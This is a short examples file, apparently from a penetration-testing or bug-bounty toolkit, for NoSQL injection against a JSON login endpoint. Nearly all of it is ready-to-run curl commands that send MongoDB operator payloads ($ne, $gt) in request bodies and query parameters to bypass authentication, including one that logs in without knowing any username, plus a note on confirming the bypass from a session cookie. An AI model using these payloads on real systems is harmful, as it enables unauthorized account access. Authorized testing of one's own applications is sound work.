# nosqli — Examples

Login endpoint `POST /api/login` taking JSON. Own test account `you@test.com`.

```bash
D=target.com
B="https://app.$D/api/login"

curl -s -o /dev/null -w 'normal: %{http_code}\n' -X POST "$B" -H 'Content-Type: application/json' \
  -d '{"username":"you@test.com","password":"wrong"}'
curl -s -w '\nbypass $ne: %{http_code}\n' -X POST "$B" -H 'Content-Type: application/json' \
  -d '{"username":"you@test.com","password":{"$ne":"wrong"}}' | head -c 200; echo
curl -s -w '\nbypass $gt: %{http_code}\n' -X POST "$B" -H 'Content-Type: application/json' \
  -d '{"username":{"$gt":""},"password":{"$gt":""}}' | head -c 200; echo

# query-param style
curl -s -o /dev/null -w 'param-style: %{http_code}\n' "https://app.$D/login?username=you@test.com&password[$ne]=wrong"
```

200 + session cookie on the bypass = auth bypass confirmed. Log to `nosqli-leads.json` + `notes/`.
